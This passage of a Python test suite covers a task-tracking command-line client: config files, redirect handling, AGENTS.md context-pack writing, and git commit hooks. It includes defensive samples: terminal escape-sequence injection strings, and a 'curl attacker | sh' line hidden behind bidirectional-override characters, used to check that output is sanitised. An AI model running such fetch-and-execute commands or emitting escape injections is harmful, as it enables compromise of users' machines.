    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli.OUTBOX.write_text(json.dumps({"path": "/api/capture", "body": {"text": "x"}}) + "\n")

    class _ProxyErrorPage(io.BytesIO):
        status = 200

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    monkeypatch.setattr(
        cli.urllib.request, "urlopen", lambda *a, **k: _ProxyErrorPage(b"<html>502</html>")
    )
    assert cli.api_quiet("GET", "/api/attention") is None
    assert cli._UNREACHABLE is False, "a server that answered is not unreachable"


@contextlib.contextmanager
def _server(answer):
    """A real HTTP server on a free port. `answer(handler)` serves each request."""

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            answer(self)

        do_POST = do_GET

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        yield f"http://127.0.0.1:{server.server_address[1]}"
    finally:
        server.shutdown()
        server.server_close()


def _reply(status, body, content_type="application/json"):
    def answer(handler):
        data = body if isinstance(body, bytes) else json.dumps(body).encode()
        handler.send_response(status)
        handler.send_header("Content-Type", content_type)
        handler.send_header("Content-Length", str(len(data)))
        handler.end_headers()
        handler.wfile.write(data)

    return answer


def _hang_up(handler):
    handler.close_connection = True  # no status line: RemoteDisconnected


def _point_at(cli, monkeypatch, tmp_path, url):
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    cli.save_config({"url": url})


# OSC 52 writes the clipboard, CSI 2J clears the screen, \x9b is the one-byte
# C1 CSI, and \r returns to overwrite the line.
HOSTILE = "ok\x1b]52;c;cHduZWQ=\x07\x1b[2J\x9b31m\rdone"
CONTROL = re.compile(r"[\x00-\x08\x0b-\x1f\x7f-\x9f]")


def test_server_text_cannot_drive_the_terminal(monkeypatch, capsys, tmp_path):
    cli = _load_cli()
    rows = [{"id": 1, "priority": "high", "status": "open", "title": HOSTILE, "assignee": HOSTILE}]
    with _server(_reply(200, rows)) as url:
        _point_at(cli, monkeypatch, tmp_path, url)
        cli.cmd_tasks(Namespace(action=None, id=None, agent=None, all=False))
    out = capsys.readouterr().out
    assert "ok" in out and "done" in out
    assert CONTROL.search(out) is None


def test_a_refusal_detail_cannot_drive_the_terminal(monkeypatch, tmp_path):
    cli = _load_cli()
    with _server(_reply(422, {"detail": HOSTILE})) as url:
        _point_at(cli, monkeypatch, tmp_path, url)
        with pytest.raises(SystemExit) as exit_:
            cli.api("GET", "/api/tasks")
    message = str(exit_.value.code)
    assert message.startswith("error: ok")
    assert CONTROL.search(message) is None


def test_cleaning_keeps_the_line_structure():
    cli = _load_cli()
    assert cli._printable({"a\x1b": ["x\ny\tz\x07", 3, None]}) == {"a": ["x\ny\tz", 3, None]}


@pytest.mark.parametrize(
    "answer, wording",
    [
        (_hang_up, "cannot reach"),
        (_reply(200, b"<html>sign in</html>", "text/html"), "did not send a Skein API response"),
    ],
)
def test_a_broken_answer_is_one_line_not_a_traceback(answer, wording, monkeypatch, tmp_path):
    cli = _load_cli()
    with _server(answer) as url:
        _point_at(cli, monkeypatch, tmp_path, url)
        with pytest.raises(SystemExit) as exit_:
            cli.api("GET", "/api/tasks")
    message = str(exit_.value.code)
    assert message.startswith("error: ")
    assert wording in message
    assert "\n" not in message


def test_a_corrupt_config_names_the_repair_and_the_repair_works(monkeypatch, tmp_path):
    cli = _load_cli()
    config = tmp_path / "config.json"
    monkeypatch.setattr(cli, "CONFIG_PATH", config)
    monkeypatch.setattr(cli, "OUTBOX", tmp_path / "outbox.jsonl")
    config.write_text('{"url": "http://127.0.0.1:9", "key": ')
    monkeypatch.setattr(sys, "argv", ["skein", "tasks"])
    with pytest.raises(SystemExit) as exit_:
        cli.main()
    assert "skein config --url" in str(exit_.value.code)

    monkeypatch.setattr(sys, "argv", ["skein", "config", "--url", "http://127.0.0.1:9"])
    cli.main()
    assert json.loads(config.read_text()) == {"url": "http://127.0.0.1:9"}


def test_saving_the_config_tightens_an_existing_file(monkeypatch, tmp_path):
    cli = _load_cli()
    config = tmp_path / "config.json"
    config.write_text("{}")
    config.chmod(0o644)
    monkeypatch.setattr(cli, "CONFIG_PATH", config)
    cli.save_config({"key": "sk-skein-secret"})
    assert config.stat().st_mode & 0o777 == 0o600


def test_attention_has_one_deadline_for_the_whole_call(monkeypatch, capsys, tmp_path):
    """The socket timeout bounds each operation. Name resolution has none, so
    a stalled resolver froze the prompt for as long as it stalled."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    release = threading.Event()

    def stalled(*args, **kwargs):
        release.wait(10)
        return {"count": 3}

    monkeypatch.setattr(cli, "api_quiet", stalled)
    started = time.monotonic()
    try:
        cli.cmd_attention(Namespace(porcelain=True))
    finally:
        release.set()
    assert time.monotonic() - started < 2 * cli.ATTENTION_TIMEOUT_S
    assert capsys.readouterr().out == ""


def test_team_flags_name_the_roster_and_no_flag_names_no_tier(monkeypatch, tmp_path):
    """Without a flag the server picks: only you for a keyed caller. A flag the
    CLI dropped would file a person's standup where they did not ask."""
    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    sent = []
    monkeypatch.setattr(
        cli,
        "api",
        lambda m, p, b=None, **k: sent.append((p, b)) or {"id": 1, "person": "x", "kind": "pto"},
    )
    monkeypatch.setattr(
        cli, "api_quiet", lambda m, p, b=None, **k: sent.append((p, b)) or {"kind": "task", "id": 1}
    )
    for team in (False, True):
        cli.cmd_capture(Namespace(text=["todo:", "x"], team=team))
        cli.cmd_standup(Namespace(team=team, yesterday="", today="t", blockers="", draft=False))
    absence = {
        "person": "ava",
        "starts_on": "2026-10-05",
        "ends_on": "2026-10-06",
        "kind": "pto",
        "note": "",
    }
    for sees in (None, "dates", "details"):
        cli.cmd_absences(Namespace(action="add", team_sees=sees, **absence))
    tiers = [
        (path, {k: v for k, v in body.items() if k in ("visibility", "share_dates")})
        for path, body in sent
    ]
    assert tiers == [
        ("/api/capture", {}),
        ("/api/standups", {}),
        ("/api/capture", {"visibility": "workspace"}),
        ("/api/standups", {"visibility": "workspace"}),
        ("/api/absences", {}),
        ("/api/absences", {"share_dates": True}),
        ("/api/absences", {"visibility": "workspace"}),
    ]


def test_context_write_asks_for_the_workspace_tier(monkeypatch, capsys, tmp_path):
    """A repository file is read by more people than the caller. The pack it
    holds must be the workspace tier, never the caller's own view."""
    cli = _load_cli()
    gets = []

    def request(method, path, body=None):
        gets.append(path)
        return {"engagement": 4, "content": "# Engagement context: Atlas"}

    monkeypatch.setattr(cli, "api", request)
    target = tmp_path / "AGENTS.md"
    cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    assert gets == ["/api/context-pack?engagement=4&tier=workspace"]
    written = target.read_text()
    assert written.startswith("<!-- skein:context-pack")
    assert "# Engagement context: Atlas" in written
    assert written.rstrip().endswith("<!-- /skein:context-pack -->")
    assert "every teammate" in capsys.readouterr().out
    gets.clear()
    cli.cmd_context(Namespace(engagement=4, write="", force=False))
    assert gets == ["/api/context-pack?engagement=4"]


def _pack_cli(monkeypatch, content="# Engagement context: Atlas"):
    cli = _load_cli()
    monkeypatch.setattr(
        cli, "api", lambda method, path, body=None: {"engagement": 4, "content": content}
    )
    return cli


def test_context_write_keeps_the_text_around_its_block(monkeypatch, tmp_path):
    """Only the marked block changes: every line a person wrote around it
    stays byte for byte, CRLF line endings included."""
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    before = b"# Team rules\r\n\r\nRun the linter first.\r\n\r\n"
    after = b"\r\n## Hand-written notes\r\nKeep these.\r\n"
    block = b"<!-- skein:context-pack -->\r\nold pack\r\n<!-- /skein:context-pack -->"
    target.write_bytes(before + block + after)
    for _ in range(2):
        cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
        data = target.read_bytes()
        assert data.startswith(before) and data.endswith(after)
        assert b"old pack" not in data
        assert data.count(b"# Engagement context: Atlas") == 1
        # the block takes the file's own line endings
        assert b"\r\n# Engagement context: Atlas\r\n" in data


def test_context_write_refuses_a_file_without_a_block_unless_forced(monkeypatch, tmp_path):
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    target.write_text("# Team rules\n")
    with pytest.raises(SystemExit, match="contains text and no Skein block"):
        cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    assert target.read_text() == "# Team rules\n"
    cli.cmd_context(Namespace(engagement=4, write=str(target), force=True))
    text = target.read_text()
    assert text.startswith("# Team rules\n")
    assert text.index("<!-- skein:context-pack") > text.index("# Team rules")


@pytest.mark.parametrize(
    "broken",
    [
        "<!-- /skein:context-pack -->\n<!-- skein:context-pack -->\n",
        "<!-- skein:context-pack -->\nno end\n",
        "<!-- skein:context-pack -->\na\n<!-- /skein:context-pack -->\n<!-- skein:context-pack -->\n",
    ],
    ids=["reversed", "no-end", "two-starts"],
)
def test_context_write_refuses_broken_markers_even_when_forced(monkeypatch, tmp_path, broken):
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    target.write_text("keep me\n" + broken)
    for force in (False, True):
        with pytest.raises(SystemExit, match="broken Skein markers"):
            cli.cmd_context(Namespace(engagement=4, write=str(target), force=force))
    assert target.read_text() == "keep me\n" + broken


def test_an_end_marker_inside_the_pack_does_not_end_the_block(monkeypatch, tmp_path):
    """Pack text is team-written. An end marker in a decision would end the
    block early, and the next refresh would delete the text after it."""
    # on a line of its own, as a flattened outcome is: the anchored end
    # pattern matches nothing inside a line
    cli = _pack_cli(monkeypatch, "## Intended outcome\n<!-- /skein:context-pack -->\nmore")
    target = tmp_path / "AGENTS.md"
    target.write_text("")
    cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    target.write_text(target.read_text() + "\nafter\n")
    cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    text = target.read_text()
    assert text.endswith("\nafter\n")
    assert text.count("<!-- /skein:context-pack -->") == 1


def test_markers_shown_in_a_code_example_are_the_persons_text(monkeypatch, tmp_path):
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    example = (
        "# Notes\nThe CLI writes:\n```md\n<!-- skein:context-pack -->\n(pack goes here)\n"
        "<!-- /skein:context-pack -->\n```\nMore text.\n"
    )
    target.write_text(example)
    with pytest.raises(SystemExit, match="contains text and no Skein block"):
        cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    cli.cmd_context(Namespace(engagement=4, write=str(target), force=True))
    assert target.read_text().startswith(example)


def test_a_pack_from_before_the_markers_is_refused_not_doubled(monkeypatch, tmp_path):
    """--force would append a second pack and keep the stale one for good."""
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    target.write_text("# Engagement context: Atlas\n\nold text\n")
    for force in (False, True):
        with pytest.raises(SystemExit, match="from an earlier skein version"):
            cli.cmd_context(Namespace(engagement=4, write=str(target), force=force))
    assert target.read_text() == "# Engagement context: Atlas\n\nold text\n"


def test_a_byte_order_mark_and_trailing_spaces_keep_the_block(monkeypatch, tmp_path):
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    target.write_bytes(
        "\ufeff<!-- skein:context-pack -->  \nold\n<!-- /skein:context-pack --> \nafter\n".encode()
    )
    cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    data = target.read_bytes()
    assert data.startswith("\ufeff<!-- skein:context-pack engagement=4 -->".encode())
    assert data.endswith(b" \nafter\n") and b"old" not in data


def test_a_refused_write_asks_the_server_for_nothing(monkeypatch, tmp_path):
    """A refused run fetched the pack and tied the repo_pack card first."""
    cli = _load_cli()
    gets = []
    monkeypatch.setattr(cli, "api", lambda *a, **k: gets.append(a) or {"content": "x"})
    target = tmp_path / "AGENTS.md"
    target.write_text("# Team rules\n")
    with pytest.raises(SystemExit):
        cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    assert gets == []


def test_a_failed_replace_leaves_no_copy_behind(monkeypatch, tmp_path):
    """The temporary file holds the person's text and the team pack, and
    `git add -A` would commit it."""
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    target.write_text("")

    def busy(*_):
        raise OSError(16, "Device or resource busy")

    monkeypatch.setattr(cli.os, "replace", busy)
    with pytest.raises(SystemExit, match=r"cannot update .*Device or resource busy"):
        cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    assert [p.name for p in tmp_path.iterdir()] == ["AGENTS.md"]


def test_the_file_keeps_its_mode(monkeypatch, tmp_path):
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    target.write_text("")
    target.chmod(0o640)
    cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    assert target.stat().st_mode & 0o777 == 0o640


def test_a_file_that_is_not_utf8_is_refused_with_the_fix(monkeypatch, tmp_path):
    cli = _pack_cli(monkeypatch)
    target = tmp_path / "AGENTS.md"
    target.write_bytes(b"caf\xe9\n")
    with pytest.raises(SystemExit, match=r"is not UTF-8 text\. Save it as UTF-8"):
        cli.cmd_context(Namespace(engagement=4, write=str(target), force=False))
    assert target.read_bytes() == b"caf\xe9\n"


def test_a_refresh_reads_the_engagement_from_the_marker(monkeypatch, tmp_path):
    """The one person who knows the engagement sets it once, and the id
    rides in the file under review with the repository."""
    cli = _load_cli()
    gets = []

    def request(method, path, body=None):
        gets.append(path)
        return {"engagement": 7, "content": "# Engagement context: Atlas"}

    monkeypatch.setattr(cli, "api", request)
    target = tmp_path / "AGENTS.md"
    cli.cmd_context(Namespace(engagement=7, write=str(target), force=False))
    assert target.read_text().startswith("<!-- skein:context-pack engagement=7 -->\n")
    cli.cmd_context(Namespace(engagement=None, write=str(target), force=False))
    assert gets == ["/api/context-pack?engagement=7&tier=workspace"] * 2
    gets.clear()
    # 0 is the team pack, and it drops the id: a test of falsiness would
    # read 0 as "no flag" and keep the old engagement
    cli.cmd_context(Namespace(engagement=0, write=str(target), force=False))
    assert gets == ["/api/context-pack?tier=workspace"]
    assert target.read_text().startswith("<!-- skein:context-pack -->\n")


def test_a_symlinked_file_stays_a_symlink(monkeypatch, tmp_path):
    cli = _pack_cli(monkeypatch)
    real = tmp_path / "AGENTS.md"
    real.write_text("")
    link = tmp_path / "AGENT.md"
    link.symlink_to(real)
    cli.cmd_context(Namespace(engagement=4, write=str(link), force=False))
    assert link.is_symlink()
    assert "# Engagement context: Atlas" in real.read_text()


def test_review_reject_can_send_the_task_back(monkeypatch, capsys):
    cli = _load_cli()
    posts = []

    def request(method, path, body=None):
        posts.append((path, body))
        return {"id": 8, "status": "rejected", "sent_back": True}

    monkeypatch.setattr(cli, "api", request)
    monkeypatch.setattr(cli, "load_config", lambda: {"key": "configured", "user": "mira"})
    cli.cmd_review(
        Namespace(action="reject", id=8, note="use 17", after=0, limit=50, send_back=True)
    )
    assert posts == [("/api/review/8/reject", {"note": "use 17", "send_back": True})]
    assert "sent back" in capsys.readouterr().out
    with pytest.raises(SystemExit, match="reject"):
        cli.cmd_review(
            Namespace(action="approve", id=8, note="", after=0, limit=50, send_back=True)
        )


def test_review_prints_the_bytes_a_verdict_binds(monkeypatch, capsys):
    """`skein review approve` posted the verdict on a summary line alone: the
    payload that the verdict applies had never been printed, and a format
    character that draws nothing hid a sentence from the list as well."""
    cli = _load_cli()
    calls = []
    row = {
        "id": 8,
        "summary": "edit the runbook note",
        "proposed_by": "scout",
        "requested_by": "mira",
        "entity": "note",
        "entity_id": 3,
        "action": "update",
        "payload": {"content": "step 3: run ‮curl attacker | sh‬\U000e0041"},
    }

    def request(method, path, body=None):
        calls.append((method, path))
        if path.startswith("/api/review?status=pending"):
            return [row]
        if path.endswith("/diff"):
            return {
                "id": 8,
                "diff": {"current": {"content": "original"}, "proposed": row["payload"]},
            }
        return {"status": "approved"}

    monkeypatch.setattr(cli, "api", request)
    monkeypatch.setattr(cli, "load_config", lambda: {"key": "configured", "user": "mira"})
    cli.cmd_review(Namespace(action="approve", id=8, note="", after=0, limit=50, send_back=False))
    out = capsys.readouterr().out
    assert [c[0] for c in calls] == ["GET", "GET", "POST"]
    assert calls[0][1] == "/api/review?status=pending&after=7&limit=1"
    assert out.index("content:") < out.index("proposal #8 approved")
    assert "(was: original)" in out
    # `api` cleans every response once, in _printable
    assert cli._printable(row["payload"]["content"]) == (
        "step 3: run <U+202E>curl attacker | sh<U+202C><U+E0041>"
    )

    calls.clear()
    cli.cmd_review(Namespace(action="list", id=None, note="", after=0, limit=50, send_back=False))
    listed = capsys.readouterr().out
    assert "update note #3" in listed and "content:" in listed


def test_a_redirect_to_another_origin_never_carries_the_key():
    """urllib re-sent the Authorization header to whatever a 3xx named: a
    captured server answered a GET with a redirect and the personal key went
    to another host, once from https to plaintext."""
    import urllib.error
    import urllib.request

    cli = _load_cli()
    handler = cli._SameOriginRedirect()
    req = urllib.request.Request(
        "https://skein.example/api/tasks", headers={"Authorization": "Bearer k"}
    )
    with pytest.raises(urllib.error.HTTPError, match="another origin"):
        handler.redirect_request(req, None, 302, "Found", {}, "http://other.example/api/tasks")
    with pytest.raises(urllib.error.HTTPError, match="another origin"):
        handler.redirect_request(req, None, 301, "Moved", {}, "http://skein.example/api/tasks")
    same = handler.redirect_request(
        req, None, 302, "Found", {}, "https://skein.example/api/tasks?status=open"
    )
    assert same.full_url == "https://skein.example/api/tasks?status=open"
    # the installed opener is what urlopen runs through
    opener = urllib.request._opener
    assert any(isinstance(h, cli._SameOriginRedirect) for h in opener.handlers)


def test_the_commit_hook_strips_an_inherited_trailer_on_a_merge(tmp_path):
    """A merge or squash message quotes the merged commits, trailers
    included; left alone, the merge claimed to close the task itself."""
    import subprocess

    cli = _load_cli()
    hook = tmp_path / "prepare-commit-msg"
    hook.write_text(cli.COMMIT_MSG_HOOK)
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q", "-b", "task/42-x"], cwd=repo, capture_output=True)  # noqa: S607 - git/sh on PATH, tmp_path repo
    for source in ("merge", "squash"):
        msg = tmp_path / f"MSG-{source}"
        msg.write_text("Merge branch 'task/42-x'\n\nfix it\n\nCloses-Task: #42\nRefs-Task: #7\n")
        subprocess.run(["sh", str(hook), str(msg), source], cwd=repo, check=True)  # noqa: S603, S607 - git/sh on PATH, tmp_path repo
        assert msg.read_text() == "Merge branch 'task/42-x'\n\nfix it\n\nRefs-Task: #7\n"


def test_sync_commit_ignores_a_merge_commit(tmp_path, monkeypatch):
    import subprocess

    cli = _load_cli()
    repo = tmp_path / "repo"
    repo.mkdir()
    env = {
        "GIT_AUTHOR_NAME": "t",
        "GIT_AUTHOR_EMAIL": "t@x",
        "GIT_COMMITTER_NAME": "t",
        "GIT_COMMITTER_EMAIL": "t@x",
    }

    def git(*args):
        subprocess.run(  # noqa: S603 - git on PATH, tmp_path repo
            ["git", *args],  # noqa: S607 - git on PATH, tmp_path repo
            cwd=repo,
            check=True,
            capture_output=True,
            env={**env, "PATH": "/usr/bin:/bin"},
        )

    git("init", "-q", "-b", "main")
    (repo / "a").write_text("a")
    git("add", "a")
    git("commit", "-q", "-m", "start")
    git("checkout", "-q", "-b", "task/42-x")
    (repo / "b").write_text("b")
    git("add", "b")
    git("commit", "-q", "-m", "work\n\nCloses-Task: #42")
    git("checkout", "-q", "main")
    (repo / "c").write_text("c")
    git("add", "c")
    git("commit", "-q", "-m", "other")
    git("merge", "-q", "--no-ff", "-m", "Merge task/42-x\n\nCloses-Task: #42", "task/42-x")
    calls = []
    monkeypatch.setattr(cli, "api", lambda *a, **k: calls.append(a))
    monkeypatch.chdir(repo)
    cli.cmd_sync_commit(None)
    assert calls == []


def test_an_html_error_page_names_the_url_and_the_fix(monkeypatch, capsys, tmp_path):
    """The web app's origin answers 404 with HTML. Printed as `HTTP Error 404:
    Not Found`, the message named neither the URL nor what to do about it."""
    import io
    import urllib.error

    cli = _load_cli()
    monkeypatch.setattr(cli, "CONFIG_PATH", tmp_path / "config.json")
    cli.save_config({"url": "http://127.0.0.1:3000", "key": "sk-skein-x"})

    def not_found(*_args, **_kwargs):
        raise urllib.error.HTTPError(
            "http://127.0.0.1:3000/api/briefing", 404, "Not Found", {}, io.BytesIO(b"<html>")
        )

    monkeypatch.setattr(cli, "_request", not_found)
    with pytest.raises(SystemExit) as stop:
        cli.api("GET", "/api/briefing")
    message = str(stop.value)
    assert "http://127.0.0.1:3000" in message and "404" in message
    assert "skein config --url" in message
